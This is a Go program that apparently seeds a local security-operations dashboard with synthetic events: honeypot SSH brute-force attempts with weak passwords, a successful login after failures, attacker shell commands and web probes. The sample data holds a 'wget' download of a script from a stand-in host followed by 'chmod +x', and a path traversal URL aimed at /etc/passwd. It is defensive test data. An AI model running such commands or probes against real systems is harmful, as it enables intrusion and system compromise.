package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"net/http"
	"os"
	"time"
)

type event map[string]any

func main() {
	apiBase := flag.String("api", "http://localhost:8080", "Mini SOC API base URL")
	flag.Parse()

	events := sampleEvents(time.Now().UTC().Add(-30 * time.Minute))
	for i, event := range events {
		if err := postEvent(*apiBase, event); err != nil {
			fmt.Fprintf(os.Stderr, "seed failed at event %d: %v\n", i+1, err)
			os.Exit(1)
		}
	}
	fmt.Printf("seeded %d sample security events into %s\n", len(events), *apiBase)
}

func sampleEvents(base time.Time) []event {
	out := []event{}

	users := []string{"root", "admin", "test", "root", "ubuntu", "oracle", "admin", "root", "test", "user", "admin", "root"}
	passwords := []string{"123456", "password", "admin", "root", "qwerty", "123456", "admin", "password", "root", "123456", "qwerty", "admin"}
	for i := 0; i < 12; i++ {
		out = append(out, event{
			"timestamp":   base.Add(time.Duration(i*20) * time.Second).Format(time.RFC3339),
			"source":      "cowrie",
			"sensor_name": "tokyo-vps-01",
			"event_type":  "ssh_login_failed",
			"src_ip":      "203.0.113.10",
			"username":    users[i],
			"password":    passwords[i],
			"session_id":  fmt.Sprintf("bf-%02d", i+1),
			"raw": map[string]any{
				"eventid": "cowrie.login.failed",
				"message": "login attempt failed",
			},
		})
	}

	secondBase := base.Add(8 * time.Minute)
	for i := 0; i < 6; i++ {
		out = append(out, event{
			"timestamp":   secondBase.Add(time.Duration(i) * time.Minute).Format(time.RFC3339),
			"source":      "cowrie",
			"sensor_name": "osaka-vps-01",
			"event_type":  "ssh_login_failed",
			"src_ip":      "198.51.100.25",
			"username":    "deploy",
			"password":    "letmein",
			"session_id":  "success-after-failures",
			"raw": map[string]any{
				"eventid": "cowrie.login.failed",
				"message": "failed password for deploy",
			},
		})
	}
	out = append(out, event{
		"timestamp":   secondBase.Add(7 * time.Minute).Format(time.RFC3339),
		"source":      "cowrie",
		"sensor_name": "osaka-vps-01",
		"event_type":  "ssh_login_success",
		"src_ip":      "198.51.100.25",
		"username":    "deploy",
		"session_id":  "success-after-failures",
		"raw": map[string]any{
			"eventid": "cowrie.login.success",
			"message": "successful login for deploy",
		},
	})

	commandBase := base.Add(18 * time.Minute)
	commands := []string{"uname -a", "whoami", "wget http://example.com/a.sh", "chmod +x a.sh"}
	for i, command := range commands {
		out = append(out, event{
			"timestamp":   commandBase.Add(time.Duration(i*45) * time.Second).Format(time.RFC3339),
			"source":      "cowrie",
			"sensor_name": "tokyo-vps-01",
			"event_type":  "ssh_command",
			"src_ip":      "192.0.2.44",
			"username":    "root",
			"command":     command,
			"session_id":  "cmd-192-0-2-44",
			"raw": map[string]any{
				"eventid": "cowrie.command.input",
				"input":   command,
			},
		})
	}

	webBase := base.Add(24 * time.Minute)
	webEvents := []event{
		{
			"timestamp":   webBase.Format(time.RFC3339),
			"source":      "nginx",
			"sensor_name": "web-edge-01",
			"event_type":  "http_request",
			"src_ip":      "203.0.113.90",
			"dst_ip":      "10.0.0.10",
			"url":         "/",
			"user_agent":  "Mozilla/5.0",
			"status_code": 200,
			"raw": map[string]any{
				"method": "GET",
				"path":   "/",
			},
		},
		{
			"timestamp":   webBase.Add(90 * time.Second).Format(time.RFC3339),
			"source":      "web",
			"sensor_name": "web-edge-01",
			"event_type":  "web_attack_attempt",
			"src_ip":      "198.51.100.80",
			"dst_ip":      "10.0.0.10",
			"url":         "/login?next=../../etc/passwd",
			"user_agent":  "sqlmap/1.8",
			"status_code": 403,
			"raw": map[string]any{
				"category": "path_traversal_probe",
				"blocked":  true,
			},
		},
		{
			"timestamp":   webBase.Add(2 * time.Minute).Format(time.RFC3339),
			"source":      "nginx",
			"sensor_name": "web-edge-01",
			"event_type":  "http_request",
			"src_ip":      "203.0.113.91",
			"dst_ip":      "10.0.0.10",
			"url":         "/wp-login.php",
			"user_agent":  "curl/8.0",
			"status_code": 404,
			"raw": map[string]any{
				"method": "GET",
				"path":   "/wp-login.php",
			},
		},
	}
	out = append(out, webEvents...)
	return out
}

func postEvent(apiBase string, event event) error {
	body, err := json.Marshal(event)
	if err != nil {
		return err
	}
	resp, err := http.Post(apiBase+"/api/events", "application/json", bytes.NewReader(body))
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("unexpected response status %s", resp.Status)
	}
	return nil
}
